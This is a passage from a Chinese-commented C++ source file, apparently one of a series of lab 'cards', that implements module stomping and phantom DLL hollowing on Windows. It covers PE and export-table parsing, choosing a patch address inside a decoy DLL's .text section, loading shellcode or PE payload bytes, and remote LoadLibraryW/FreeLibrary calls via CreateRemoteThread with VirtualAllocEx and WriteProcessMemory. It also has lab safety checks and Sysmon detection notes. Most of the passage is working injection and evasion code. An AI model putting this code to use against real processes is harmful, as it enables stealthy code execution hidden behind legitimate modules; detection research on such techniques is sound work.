        info.exportSize = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    }
    // 节表紧跟在可选头之后；用 SizeOfOptionalHeader 计算偏移并检查整张表不越界
    const BYTE* opt = reinterpret_cast<const BYTE*>(&nt->OptionalHeader);
    SIZE_T secOff = static_cast<SIZE_T>(opt - b.data()) + nt->FileHeader.SizeOfOptionalHeader;
    SIZE_T secBytes = static_cast<SIZE_T>(nt->FileHeader.NumberOfSections) * sizeof(IMAGE_SECTION_HEADER);
    if (nt->FileHeader.NumberOfSections == 0 || secOff > b.size() || secBytes > b.size() - secOff) {
        why = "section table outside file"; return false;
    }
    const auto* secs = reinterpret_cast<const IMAGE_SECTION_HEADER*>(b.data() + secOff);
    // 逐节复制节名、RVA、虚拟大小与原始偏移/大小；名称按 NUL 截断 8 字节
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
        PeSec s;
        for (int k = 0; k < 8 && secs[i].Name[k] != 0; ++k) s.name.push_back(static_cast<char>(secs[i].Name[k]));
        s.va = secs[i].VirtualAddress;
        s.vsize = secs[i].Misc.VirtualSize;
        s.raw = secs[i].PointerToRawData;
        s.rawSize = secs[i].SizeOfRawData;
        info.secs.push_back(s);
        // 取首个 .text 节作为代码范围；虚拟大小取 VirtualSize，为 0 时退回 SizeOfRawData
        if (s.name == ".text" && info.textVirtSize == 0) {
            info.textRva = s.va;
            info.textVirtSize = s.vsize ? s.vsize : s.rawSize;
            info.textRaw = s.raw;
            info.textRawSize = s.rawSize;
        }
    }
    // 必须有非空 .text 且其文件范围落在缓冲内，否则无法做覆写与磁盘/内存哈希对照
    if (info.textVirtSize == 0 || info.textRawSize == 0 ||
        static_cast<UINT64>(info.textRaw) + info.textRawSize > b.size()) {
        why = ".text section missing or outside file"; return false;
    }
    return true;
}
// peRvaToOffset：把 PE 的 RVA 按节表换算为文件偏移；输入 PeInfo、RVA 与文件大小，成功写 off 返回 true，不在任何节原始数据内返回 false。
// 注意：RVA 落在节的虚拟填充区（超过 SizeOfRawData）时返回 false，避免把未初始化数据当文件字节。
bool peRvaToOffset(const PeInfo& pe, DWORD rva, size_t fileSize, size_t& off) {
    for (const auto& sec : pe.secs) {
        // 节覆盖范围取虚拟大小与原始大小的较大者；先定位节再检查是否落在原始数据区
        UINT64 span = std::max<UINT64>(sec.vsize, sec.rawSize);
        if (rva < sec.va || static_cast<UINT64>(rva) >= static_cast<UINT64>(sec.va) + span) continue;
        UINT64 delta = static_cast<UINT64>(rva) - sec.va;
        if (delta >= sec.rawSize) return false;
        // 文件偏移必须落在缓冲内；换算成功回写 off
        UINT64 o = static_cast<UINT64>(sec.raw) + delta;
        if (o >= fileSize) return false;
        off = static_cast<size_t>(o);
        return true;
    }
    // 没有任何节覆盖该 RVA（如头部 RVA 不在节表内）
    return false;
}
```

条件：见卡头前提；本段是纯内存结构校验与换算，输入缓冲由 `readFileBounded` 限制为 ≤64 MiB；对非 x64、PE32、无 `.text` 或节表越界的文件在接触目标返回 `E_VERIFY`（3）。

检测/噪声：无独立行为，随主流程（诱饵 DLL/载荷 PE 解析与校验）触发；不产生文件、进程或目标侧遥测。

### 7. 导出表查找、覆写落点选择与载荷字节准备

本段实现 `findExportRva`（从磁盘 PE 导出表按名称取函数 RVA，拒绝转发导出与越界表项）、`selectPatchRva`（变体 A 取导出函数 RVA、变体 B 取入口点 RVA，并确认载荷完整落在 `.text` 内）与 `loadPayload`（读取 `<SHELLCODE_FILE>` 或 `<PAYLOAD_PE>` 入口节演示片段）。`findExportRva` 对表偏移、序号、函数 RVA 与名称字符串逐项做缓冲边界检查，任何越界或转发项都按 `E_VERIFY` 拒绝。

```cpp
// 模块镂空与PhantomDLL.cpp 第 7/17 段：导出表查找、覆写落点选择与载荷字节准备
// findExportRva：在磁盘 PE 的导出表中按 ASCII 名称查找函数 RVA；输入文件字节、PeInfo、导出名与输出 RVA，失败写 why 返回 false。
// 不支持转发导出（函数 RVA 落入导出目录范围）与按序号导出；所有表偏移和字符串都做文件边界校验。
bool findExportRva(const std::vector<BYTE>& file, const PeInfo& pe, const std::string& name, DWORD& outRva, std::string& why) {
    if (pe.exportRva == 0 || pe.exportSize == 0) { why = "no export directory"; return false; }
    // 导出目录本体必须完整落在文件内；按副本读取避免直接引用未对齐缓冲
    size_t expOff = 0;
    if (!peRvaToOffset(pe, pe.exportRva, file.size(), expOff) || expOff + sizeof(IMAGE_EXPORT_DIRECTORY) > file.size()) {
        why = "export directory outside file"; return false;
    }
    IMAGE_EXPORT_DIRECTORY ed{};
    std::memcpy(&ed, file.data() + expOff, sizeof(ed));
    // 名称数量为 0 或过大直接拒绝，避免后续循环越界或长时间遍历
    if (ed.NumberOfNames == 0 || ed.NumberOfNames > 65536) { why = "export name count invalid"; return false; }
    // 遍历名称表：每项取名称 RVA→文件偏移、读取 NUL 结尾 ASCII 名称、取对应序号与函数 RVA
    for (DWORD i = 0; i < ed.NumberOfNames; ++i) {
        size_t namesOff = 0, nameOff = 0, ordOff = 0, funcOff = 0;
        if (!peRvaToOffset(pe, ed.AddressOfNames + i * 4, file.size(), namesOff) || namesOff + 4 > file.size()) {
            why = "export name table invalid"; return false;
        }
        DWORD nameRva = 0;
        std::memcpy(&nameRva, file.data() + namesOff, 4);
        if (!peRvaToOffset(pe, nameRva, file.size(), nameOff)) { why = "export name rva outside file"; return false; }
        // 在最多 256 字节内找 NUL 结尾，未闭合或超长按畸形导出表拒绝
        std::string cur;
        bool terminated = false;
        size_t maxLen = std::min<size_t>(256, file.size() - nameOff);
        for (size_t k = 0; k < maxLen; ++k) {
            char ch = static_cast<char>(file[nameOff + k]);
            if (!ch) { terminated = true; break; }
            cur.push_back(ch);
        }
        if (!terminated) { why = "export name not terminated"; return false; }
        if (cur != name) continue;
        // 名称命中：读序号（WORD）并核对小于 NumberOfFunctions
        if (!peRvaToOffset(pe, ed.AddressOfNameOrdinals + i * 2, file.size(), ordOff) || ordOff + 2 > file.size()) {
            why = "export ordinal table invalid"; return false;
        }
        WORD ord = 0;
        std::memcpy(&ord, file.data() + ordOff, 2);
        if (ord >= ed.NumberOfFunctions) { why = "export ordinal out of range"; return false; }
        // 按序号在函数表中取 RVA；0 或超过 SizeOfImage 判非法
        if (!peRvaToOffset(pe, ed.AddressOfFunctions + static_cast<DWORD>(ord) * 4, file.size(), funcOff) || funcOff + 4 > file.size()) {
            why = "export function table invalid"; return false;
        }
        DWORD fr = 0;
        std::memcpy(&fr, file.data() + funcOff, 4);
        if (fr == 0 || fr >= pe.sizeOfImage) { why = "export function rva invalid"; return false; }
        // 函数 RVA 落在导出目录区间表示转发到另一 DLL 的导出，本卡不解析转发
        if (fr >= pe.exportRva && fr < pe.exportRva + pe.exportSize) { why = "forwarded export unsupported"; return false; }
        outRva = fr;
        return true;
    }
    why = "export not found: " + name;
    return false;
}
// selectPatchRva：按变体选覆写 RVA（module 用导出函数、phantom 用入口点），并检查 [RVA, RVA+payloadLen) 完整落在 .text 内。
// 输入磁盘诱饵字节、PeInfo、Config、载荷长度与输出 RVA；失败写 why 返回 false（上层归 E_VERIFY）。
bool selectPatchRva(const std::vector<BYTE>& decoyFile, const PeInfo& pe, const Config& c, SIZE_T payloadLen,
                    DWORD& patchRva, std::string& why) {
    if (c.mode == "module") {
        // 变体 A 定位导出函数；导出未找到或为转发项时返回 false
        if (!findExportRva(decoyFile, pe, c.exportName, patchRva, why)) return false;
    } else {
        // 变体 B 直接以入口点作为覆写与执行起点
        patchRva = pe.entryRva;
    }
    // 用 64 位计算结尾，防止大载荷造成 32 位溢出绕过边界检查
    UINT64 end = static_cast<UINT64>(patchRva) + payloadLen;
    UINT64 textEnd = static_cast<UINT64>(pe.textRva) + pe.textVirtSize;
    if (patchRva < pe.textRva || end > textEnd) { why = "patch range outside .text"; return false; }
    return true;
}
// loadPayload：读取自备载荷文件。shellcode 模式读 <SHELLCODE_FILE> 原始字节并拒绝 MZ 头；
// pe 模式读 <PAYLOAD_PE> 校验 x64 PE 后，从入口 RVA 所在节起始偏移取最多 64 KiB 原始字节（不处理重定位/导入，仅演示）。
// 失败：文件缺失 E_NOT_FOUND(1)、读取被拒 E_PERM(4)、大小/内容类别不符 E_ARG(1)、PE 校验失败 E_VERIFY(3)。
Payload loadPayload(const Config& c) {
    Payload p;
    if (c.payloadKind == "shellcode") {
        // 原始测试桩读取并限制 1 B–16 MiB；空文件或 PE 头都按参数错误拒绝
        auto bytes = readFileBounded(toWide(c.shellcodeFile), kMaxShellcodeBytes, "shellcode file");
        if (bytes.empty()) throw CardError(1, "E_ARG", "shellcode file is empty");
        if (bytes.size() >= 2 && bytes[0] == 'M' && bytes[1] == 'Z')
            throw CardError(1, "E_ARG", "shellcode file looks like PE; use --payload pe");
        p.bytes = std::move(bytes);
        p.fromPe = false;
        emitLog(1, "INFO", "payload.loaded", 0, "raw test shellcode loaded", nullptr, static_cast<long long>(p.bytes.size()));
        return p;
    }
    // PE 模式：读取完整 PE 字节并校验 x64 头与节表
    auto peBytes = readFileBounded(toWide(c.payloadPe), kMaxPeBytes, "payload PE");
    PeInfo pi; std::string why;
    if (!parsePeBuffer(peBytes, pi, why)) throw CardError(3, "E_VERIFY", "payload PE invalid: " + why);
    // 入口 RVA 必须有文件原始数据支撑；否则无法按文件偏移取演示字节
    size_t entryOff = 0;
    if (!peRvaToOffset(pi, pi.entryRva, peBytes.size(), entryOff))
        throw CardError(3, "E_VERIFY", "payload entry RVA not backed by file data");
    // 找入口点所在节并计算其原始数据剩余长度，找不到则无法切片
    size_t remain = 0;
    for (const auto& s : pi.secs) {
        UINT64 span = std::max<UINT64>(s.vsize, s.rawSize);
        if (pi.entryRva >= s.va && static_cast<UINT64>(pi.entryRva) < static_cast<UINT64>(s.va) + span) {
            UINT64 secEnd = static_cast<UINT64>(s.raw) + s.rawSize;
            remain = secEnd > entryOff ? static_cast<size_t>(secEnd - entryOff) : 0;
            break;
        }
    }
    if (remain == 0) throw CardError(3, "E_VERIFY", "payload entry section has no raw data");
    // 限制切片最多 64 KiB，仅演示“PE 内容写入映像页”；不处理重定位、导入、TLS 与 CFG
    size_t take = std::min<size_t>(remain, kMaxPePayloadBytes);
    p.bytes.assign(peBytes.begin() + entryOff, peBytes.begin() + entryOff + take);
    p.fromPe = true;
    emitLog(1, "INFO", "payload.loaded", 0,
            "payload PE entry section slice loaded (demo bytes only, no reloc/import processing)",
            nullptr, static_cast<long long>(p.bytes.size()));
    return p;
}
```

条件：见卡头前提；本段只读取操作端本地文件并解析内存中的 PE 字节，不接触目标进程；`<PAYLOAD_PE>` 仅作为演示字节来源，不保证可作为完整 PE 运行，实际执行语义由自备位置无关测试桩决定。

检测/噪声：`payload.loaded` 为程序自产日志；读取 `<SHELLCODE_FILE>`/`<PAYLOAD_PE>` 在操作端产生普通文件读，目标进程上无模块、线程或内存事件。

### 8. ntdll 导出解析、路径规范化与目标进程安全预检

本段先定义 `throwWinError`/`throwNtStatus` 把 Win32 错误码与 NTSTATUS 归入 D02 退出码与短码，再实现路径规范化、系统目录校验与 `resolveNtdll`（解析 5 个 ntdll 导出并核对模块位于 System32 以防搜索顺序劫持），最后以 `openTarget` 完成 PID 0/4/自身拒绝、关键进程与系统映像名拒绝、WOW64/非 AMD64 拒绝与最小权限 `OpenProcess`。写模式必须由操作者显式给出 `--lab-owned`，检查模式不申请任何写权限位。

```cpp
// 模块镂空与PhantomDLL.cpp 第 8/17 段：ntdll 导出解析、路径辅助、错误归类与目标进程安全预检
// throwWinError：按 Win32 错误码归类并抛出 CardError：ERROR_ACCESS_DENIED/ERROR_NOACCESS→E_PERM(4)，
// ERROR_INVALID_PARAMETER/INVALID_ADDRESS/PARTIAL_COPY→E_VERIFY(3)，文件不存在→E_NOT_FOUND(1)，其余→E_INTERNAL(2)。
[[noreturn]] void throwWinError(const char* what, DWORD e) {
    if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS)
        throw CardError(4, "E_PERM", std::string(what) + " failed: " + winErr(e));
    if (e == ERROR_INVALID_PARAMETER || e == ERROR_INVALID_ADDRESS || e == ERROR_PARTIAL_COPY)
        throw CardError(3, "E_VERIFY", std::string(what) + " failed: " + winErr(e));
    if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)
        throw CardError(1, "E_NOT_FOUND", std::string(what) + " failed: " + winErr(e));
    throw CardError(2, "E_INTERNAL", std::string(what) + " failed: " + winErr(e));
}
// throwNtStatus：按 NTSTATUS 值归类错误（调用方只在 !ntSuccess(st) 时调用）：
// ACCESS_DENIED→E_PERM(4)；INVALID_PARAMETER/INVALID_IMAGE_FORMAT/IMAGE_MACHINE_TYPE_MISMATCH/INVALID_PAGE_PROTECTION/NOT_SUPPORTED→E_VERIFY(3)；
// OBJECT_NAME_NOT_FOUND/OBJECT_PATH_NOT_FOUND→E_NOT_FOUND(1)；其余→E_INTERNAL(2)。
[[noreturn]] void throwNtStatus(const char* what, LONG st) {
    switch (static_cast<ULONG>(st)) {
        case 0xC0000022UL:  // STATUS_ACCESS_DENIED
            throw CardError(4, "E_PERM", std::string(what) + " failed: " + ntStatusText(st));
        case 0xC000000DUL:  // STATUS_INVALID_PARAMETER
        case 0xC000007BUL:  // STATUS_INVALID_IMAGE_FORMAT
        case 0xC000012FUL:  // STATUS_IMAGE_MACHINE_TYPE_MISMATCH
        case 0xC0000045UL:  // STATUS_INVALID_PAGE_PROTECTION
        case 0xC00000BBUL:  // STATUS_NOT_SUPPORTED
            throw CardError(3, "E_VERIFY", std::string(what) + " failed: " + ntStatusText(st));
        case 0xC0000034UL:  // STATUS_OBJECT_NAME_NOT_FOUND
        case 0xC000003AUL:  // STATUS_OBJECT_PATH_NOT_FOUND
            throw CardError(1, "E_NOT_FOUND", std::string(what) + " failed: " + ntStatusText(st));
        default:
            throw CardError(2, "E_INTERNAL", std::string(what) + " failed: " + ntStatusText(st));
    }
}
// fullWidePath：用 GetFullPathNameW 把相对/绝对路径规范化为全路径；查询所需长度后一次分配缓冲，失败原样返回输入。
std::wstring fullWidePath(const std::wstring& in) {
    DWORD n = GetFullPathNameW(in.c_str(), 0, nullptr, nullptr);
    if (n == 0) return in;
    std::wstring buf(static_cast<size_t>(n), L'\0');
    DWORD got = GetFullPathNameW(in.c_str(), n, &buf[0], nullptr);
    if (got == 0 || got >= n) return in;
    buf.resize(got);
    return buf;
}
// baseNameWide：取路径最后一段（反斜杠或斜杠分隔），用于日志基名与关键系统进程名比较。
std::wstring baseNameWide(const std::wstring& p) {
    size_t pos = p.find_last_of(L"\\/");
    return pos == std::wstring::npos ? p : p.substr(pos + 1);
}
// moduleInSystem32：校验已加载模块路径位于系统目录内（忽略大小写并补尾反斜杠），防止 DLL 搜索顺序劫持到伪造 ntdll。
bool moduleInSystem32(HMODULE mod) {
    wchar_t path[MAX_PATH] = {}, sys[MAX_PATH] = {};
    if (!GetModuleFileNameW(mod, path, MAX_PATH) || !GetSystemDirectoryW(sys, MAX_PATH)) return false;
    std::wstring p = lowerWide(path), s = lowerWide(sys);
    if (s.empty() || s.back() != L'\\') s.push_back(L'\\');
    return p.size() > s.size() && p.compare(0, s.size(), s) == 0;
}
// resolveNtdll：解析本进程 ntdll 的 5 个原生导出并校验其来自 System32；任一缺失抛 CardError(3,"E_VERIFY")。
// 不链接 ntdll.lib，全部经 GetProcAddress 运行时获取，保证只在 Windows 10/11 上按需使用。
void resolveNtdll() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll || !moduleInSystem32(ntdll)) throw CardError(3, "E_VERIFY", "ntdll.dll not loaded from System32");
    // 逐个取导出地址；任一为 nullptr 说明该接口不可用，拒绝继续操作
    g_pfnNtCreateSection = reinterpret_cast<PFN_NtCreateSection>(GetProcAddress(ntdll, "NtCreateSection"));
    g_pfnNtMapViewOfSection = reinterpret_cast<PFN_NtMapViewOfSection>(GetProcAddress(ntdll, "NtMapViewOfSection"));
    g_pfnNtUnmapViewOfSection = reinterpret_cast<PFN_NtUnmapViewOfSection>(GetProcAddress(ntdll, "NtUnmapViewOfSection"));
    g_pfnNtCreateThreadEx = reinterpret_cast<PFN_NtCreateThreadEx>(GetProcAddress(ntdll, "NtCreateThreadEx"));
    g_pfnNtQueryVirtualMemory = reinterpret_cast<PFN_NtQueryVirtualMemory>(GetProcAddress(ntdll, "NtQueryVirtualMemory"));
    if (!g_pfnNtCreateSection || !g_pfnNtMapViewOfSection || !g_pfnNtUnmapViewOfSection ||
        !g_pfnNtCreateThreadEx || !g_pfnNtQueryVirtualMemory)
        throw CardError(3, "E_VERIFY", "required ntdll export not found");
}
// isCriticalImageName：判断小写映像基名是否命中关键系统进程黑名单（System、Registry、smss/csrss/wininit/services/lsass/winlogon/svchost/dwm/fontdrvhost）。
bool isCriticalImageName(const std::wstring& nameLower) {
    static const wchar_t* kBlocked[] = {L"system", L"registry", L"memory compression", L"smss.exe", L"csrss.exe",
        L"wininit.exe", L"services.exe", L"lsass.exe", L"winlogon.exe", L"svchost.exe", L"dwm.exe", L"fontdrvhost.exe"};
    for (const wchar_t* b : kBlocked) if (nameLower == b) return true;
    return false;
}
// openTarget：按模式打开目标进程并完成安全预检。输入 PID、是否写模式与 --lab-owned，返回进程句柄（调用方关闭）。
// 拒绝条件：PID 0/4/当前 PID、写模式未确认 --lab-owned、IsProcessCritical 为真、关键系统映像名、WOW64 或非 AMD64。
// 失败分支：OpenProcess 参数错误（PID 不存在）归 E_NOT_FOUND(1)，拒绝访问归 E_PERM(4)，其他归 E_INTERNAL(2)。
HANDLE openTarget(DWORD pid, bool forWrite, bool labOwned) {
    if (pid == 0 || pid == 4 || pid == GetCurrentProcessId())
        throw CardError(1, "E_ARG", "target pid 0/4/self refused");
    // 写模式必须有操作者显式确认，防止误对未知进程执行覆写
    if (forWrite && !labOwned) throw CardError(1, "E_ARG", "--lab-owned is required for write modes");
    // 最小权限打开：写模式申请 VM_OPERATION/VM_WRITE/CREATE_THREAD，检查模式只有查询与读
    DWORD access = forWrite ? kAccessAction : kAccessInspect;
    HANDLE h = OpenProcess(access, FALSE, pid);
    if (!h) {
        DWORD e = GetLastError();
        if (e == ERROR_INVALID_PARAMETER) throw CardError(1, "E_NOT_FOUND", "target pid not found");
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "OpenProcess denied: " + winErr(e));
        throw CardError(2, "E_INTERNAL", "OpenProcess failed: " + winErr(e));
    }
    // 关键进程标志（Vista+）与系统映像名黑名单双重拒绝，避免误触系统关键进程
    BOOL critical = FALSE;
    if (IsProcessCritical(h, &critical) && critical) {
        CloseHandle(h); throw CardError(1, "E_ARG", "critical process refused");
    }
    // 取目标映像路径并只保留基名做日志与黑名单比较；查询失败按错误码拒绝
    wchar_t img[MAX_PATH] = {}; DWORD imgLen = MAX_PATH;
    if (!QueryFullProcessImageNameW(h, 0, img, &imgLen)) {
        DWORD e = GetLastError(); CloseHandle(h);
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "QueryFullProcessImageNameW denied");
        throw CardError(3, "E_VERIFY", "QueryFullProcessImageNameW failed: " + winErr(e));
    }
    std::wstring lowerImg = lowerWide(img);
    if (isCriticalImageName(baseNameWide(lowerImg))) {
        CloseHandle(h); throw CardError(1, "E_ARG", "system/critical image refused");
    }
    // 架构检查：优先 IsWow64Process2（Win10 1709+）读目标有效机器类型；WOW64（x86 进程）按同架构前提拒绝
    using PFN_IsWow64Process2 = BOOL (WINAPI*)(HANDLE, USHORT*, USHORT*);
    auto pWow2 = reinterpret_cast<PFN_IsWow64Process2>(GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "IsWow64Process2"));
    USHORT pm = 0, nm = 0;
    if (pWow2 && pWow2(h, &pm, &nm)) {
        if (pm == IMAGE_FILE_MACHINE_I386) {
            CloseHandle(h); throw CardError(3, "E_VERIFY", "WOW64 target is not supported; same x64 architecture required");
        }
        if (nm != IMAGE_FILE_MACHINE_AMD64) {
            CloseHandle(h); throw CardError(3, "E_VERIFY", "host/target architecture is not AMD64");
        }
    } else {
        // 旧接口回退：本进程按 x64 构建，目标若为 WOW64 同样拒绝
        BOOL wow = FALSE;
        if (!IsWow64Process(h, &wow) || wow) {
            CloseHandle(h); throw CardError(3, "E_VERIFY", "WOW64 or unknown target architecture");
        }
    }
    // 全部预检通过后记一条自产日志，仅含 PID 与映像基名
    emitLog(1, "INFO", "target.checked", 0,
            "target process opened and lab safety checks passed: pid=" + std::to_string(pid) +
            " image=" + wideToUtf8(baseNameWide(std::wstring(img))));
    return h;
}
```

条件：见卡头前提；本段另需当前进程可从 System32 加载 `ntdll.dll`（Windows 10/11 默认），目标为同架构非关键自建进程且句柄权限足够；检查模式不要求 `PROCESS_VM_OPERATION`/`PROCESS_VM_WRITE`。

检测/噪声：`OpenProcess` 会产生 Sysmon 10（ProcessAccess）候选事件（写模式掩码含 `0x8`/`0x20`/`0x2`/`0x400`/`0x1000`，检查模式仅查询与读位）；`IsProcessCritical`/`QueryFullProcessImageNameW`/`IsWow64Process2` 为只读查询，不安装钩子、不访问网络；`target.checked` 是本程序自产日志。

### 9. 目标模块枚举与远程 LoadLibraryW/FreeLibraryW 调用

本段实现变体 A 所需的三个远程模块原语：`findRemoteModule` 以 `EnumProcessModules`/`GetModuleFileNameExW`/`GetModuleInformation` 按规范化全路径查找诱饵模块并返回真实基址与 `SizeOfImage`；`remoteLoadLibrary` 把宽字符路径写入目标 `PAGE_READWRITE` 私有页并以 `CreateRemoteThread(LoadLibraryW)` 触发加载，等待后回收缓冲；`remoteFreeLibrary` 在线程结束后（或回滚时）以远线程调用 `FreeLibraryW` 收回本卡增加的引用。三者都不使用远线程退出码作为 64 位模块基址。

```cpp
// 模块镂空与PhantomDLL.cpp 第 9/17 段：目标模块枚举与远程 LoadLibraryW/FreeLibraryW 调用
// findRemoteModule：枚举目标进程模块并按规范化全路径（忽略大小写）匹配；输入进程句柄与预期 DLL 全路径，
// 命中时输出基址、SizeOfImage 与目标侧路径并返回 true；未命中或枚举失败返回 false（上层按模式决定 E_VERIFY 或 inspect 结果）。
bool findRemoteModule(HANDLE h, const std::wstring& fullPath, HMODULE& base, DWORD& size, std::wstring& foundPath) {
    std::vector<HMODULE> mods(256);
    DWORD needed = 0;
    // 先按 256 项取快照；所需缓冲更大时扩容重试一次，避免模块较多被截断
    if (!EnumProcessModules(h, mods.data(), static_cast<DWORD>(mods.size() * sizeof(HMODULE)), &needed)) return false;
    if (needed > mods.size() * sizeof(HMODULE)) {
        mods.assign(needed / sizeof(HMODULE) + 16, nullptr);
        if (!EnumProcessModules(h, mods.data(), static_cast<DWORD>(mods.size() * sizeof(HMODULE)), &needed)) return false;
    }
    size_t count = needed / sizeof(HMODULE);
    std::wstring want = lowerWide(fullWidePath(fullPath));
    // 逐模块取路径并规范化比较；GetModuleFileNameExW 需要 PROCESS_QUERY_INFORMATION|PROCESS_VM_READ
    for (size_t i = 0; i < count && i < mods.size(); ++i) {
        if (!mods[i]) continue;
        wchar_t path[512] = {}; DWORD n = GetModuleFileNameExW(h, mods[i], path, 512);
        if (n == 0 || n >= 512) continue;
        std::wstring cur = lowerWide(fullWidePath(path));
        if (cur != want) continue;
        // 命中模块：用 GetModuleInformation 取真实载入基址与映像大小，而非猜测
        MODULEINFO mi{};
        if (!GetModuleInformation(h, mods[i], &mi, sizeof(mi))) return false;
        base = reinterpret_cast<HMODULE>(mi.lpBaseOfDll);
        size = mi.SizeOfImage;
        foundPath = path;
        return true;
    }
    return false;
}
// remoteLoadLibrary：在目标内远线程调用 LoadLibraryW(<DECOY_DLL>)；输入进程句柄、全路径与等待毫秒，成功返回 true。
// 用非 0 退出码判断加载动作成功，基址由 findRemoteModule 另行查询（x64 HMODULE 低 32 位退出码不足以表示地址）。
// 失败分支：VirtualAllocEx/WriteProcessMemory/CreateRemoteThread 抛 CardError；等待超时 E_TIMEOUT(2)；退出码 0 → E_VERIFY(3)。
bool remoteLoadLibrary(HANDLE h, const std::wstring& fullPath, DWORD waitMs) {
    HMODULE localKernel = GetModuleHandleW(L"kernel32.dll");
    if (!localKernel) throw CardError(2, "E_INTERNAL", "kernel32.dll handle unavailable");
    // 取本进程 kernel32!LoadLibraryW 地址；同一系统会话下与目标映射地址一致，仅用于教学靶场
    LPTHREAD_START_ROUTINE pLoad = reinterpret_cast<LPTHREAD_START_ROUTINE>(GetProcAddress(localKernel, "LoadLibraryW"));
    if (!pLoad) throw CardError(2, "E_INTERNAL", "LoadLibraryW address not found");
    // 宽字符路径连同结尾 NUL 写入目标私有可读写页，远线程退出后立即释放
    SIZE_T bytes = (fullPath.size() + 1) * sizeof(wchar_t);
    PVOID remotePath = VirtualAllocEx(h, nullptr, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remotePath) throwWinError("VirtualAllocEx(path)", GetLastError());
    SIZE_T written = 0;
    if (!WriteProcessMemory(h, remotePath, fullPath.c_str(), bytes, &written) || written != bytes) {
        DWORD e = GetLastError(); VirtualFreeEx(h, remotePath, 0, MEM_RELEASE);
        throwWinError("WriteProcessMemory(path)", e);
    }
    // 记录加载请求；bytes 只含 UTF-16 路径缓冲长度，不含路径内容
    emitLog(1, "INFO", "module.load_request", 0, "LoadLibraryW remote thread requested for decoy dll",
            nullptr, static_cast<long long>(bytes));
    HANDLE th = CreateRemoteThread(h, nullptr, 0, pLoad, remotePath, 0, nullptr);
    if (!th) {
        DWORD e = GetLastError(); VirtualFreeEx(h, remotePath, 0, MEM_RELEASE);
        throwWinError("CreateRemoteThread(LoadLibraryW)", e);
    }
    // 等待加载线程退出；先取退出码，再关闭线程句柄并释放远程路径缓冲
    DWORD w = WaitForSingleObject(th, waitMs);
    DWORD exitCode = 0;
    if (w == WAIT_OBJECT_0) GetExitCodeThread(th, &exitCode);
    CloseHandle(th);
    VirtualFreeEx(h, remotePath, 0, MEM_RELEASE);
    if (w != WAIT_OBJECT_0) throw CardError(2, "E_TIMEOUT", "LoadLibraryW remote thread wait timed out");
    // LoadLibraryW 返回 0 表示路径无效、位数不符或 DllMain 返回 FALSE；非 0 才继续查找模块基址
    if (exitCode == 0) throw CardError(3, "E_VERIFY", "LoadLibraryW returned 0 (path invalid or DllMain failed)");
    return true;
}
// remoteFreeLibrary：在目标内远线程调用 FreeLibraryW(hMod) 收回本卡 LoadLibraryW 增加的引用计数；成功返回 true 并记 module.unloaded。
// 失败只记 WARN 并返回 false，不抛异常，供成功收尾与回滚路径共用；目标已退出或句柄失效时会返回 false。
bool remoteFreeLibrary(HANDLE h, HMODULE mod) {
    if (!h || !mod) return true;
    LPTHREAD_START_ROUTINE pFree = reinterpret_cast<LPTHREAD_START_ROUTINE>(GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "FreeLibrary"));
    if (!pFree) return false;
    // HMODULE 作为线程参数直接放入 lpParameter（x64 寄存器传参），不需要远程缓冲
    HANDLE th = CreateRemoteThread(h, nullptr, 0, pFree, reinterpret_cast<LPVOID>(mod), 0, nullptr);
    if (!th) {
        emitLog(2, "WARN", "module.unload_failed", 4, "CreateRemoteThread(FreeLibraryW) failed: " + winErr(GetLastError()));
        return false;
    }
    // 等待卸载线程最多 3 秒；超时或失败不视为致命错误，仅记录 WARN
    DWORD w = WaitForSingleObject(th, 3000);
    CloseHandle(th);
    if (w != WAIT_OBJECT_0) {
        emitLog(2, "WARN", "module.unload_failed", 2, "FreeLibraryW remote thread did not finish in 3000 ms");
        return false;
    }
    emitLog(1, "INFO", "module.unloaded", 0, "remote FreeLibraryW completed for decoy dll");
    return true;
}
```

条件：见卡头前提；本段另需目标句柄具备 `PROCESS_QUERY_INFORMATION`、`PROCESS_VM_READ`、`PROCESS_VM_WRITE`、`PROCESS_VM_OPERATION`、`PROCESS_CREATE_THREAD`；诱饵 DLL 路径在目标视角下可解析（建议传绝对路径），目标与注入端同为 x64。

检测/噪声：`remoteLoadLibrary` 在目标产生 Sysmon 8（`CreateRemoteThread`，`StartAddress` 指向 `kernel32!LoadLibraryW`）、Sysmon 10（`ProcessAccess` 掩码含 VM 写/操作与 `PROCESS_CREATE_THREAD`）与 Sysmon 7（`ImageLoad` 加载合法签名或自备 DLL，`ImageLoaded` 为其路径）；`remoteFreeLibrary` 产生远线程起点 `kernel32!FreeLibrary` 与对应引用计数变化；`VirtualAllocEx(PAGE_READWRITE)` 为 `MEM_PRIVATE` 非可执行页，不直接产生可执行私有页告警。

### 10. 远程读写、内存映射文件名查询与磁盘-内存哈希对照

本段提供 `readRemoteFull`/`writeRemoteFull`（全量读写并核对长度，短读/短写归 `E_VERIFY`）、`queryMappedFilename`（`NtQueryVirtualMemory(MemoryMappedFilenameInformation)` 取目标地址的映像/映射来源文件路径，先验证返回缓冲指针范围）与 `verifyTextAndPath`（在 `before`/`after`/`inspect` 三个阶段记录来源基名与 `.text` 的磁盘/内存 SHA-256 相等位）。这些函数只读目标页面，不修改保护或字节，供两变体在覆写前后各调用一次。

```cpp
// 模块镂空与PhantomDLL.cpp 第 10/17 段：远程读写、内存映射文件名查询与磁盘-内存哈希对照
// readRemoteFull：ReadProcessMemory 全量读取目标缓冲；输入句柄、目标地址、本地缓冲、长度与用途名，无返回值，失败抛 CardError。
// 短读或 ERROR_PARTIAL_COPY（目标页不可读/模块已卸载）归 E_VERIFY(3)，权限拒绝归 E_PERM(4)，其他按 winErr 归类。
void readRemoteFull(HANDLE h, PVOID addr, void* buf, SIZE_T len, const char* what) {
    SIZE_T got = 0;
    if (!ReadProcessMemory(h, addr, buf, len, &got) || got != len) {
        DWORD e = GetLastError();
        if (e == ERROR_PARTIAL_COPY) throw CardError(3, "E_VERIFY", std::string(what) + " short read in target");
        throwWinError(what, e);
    }
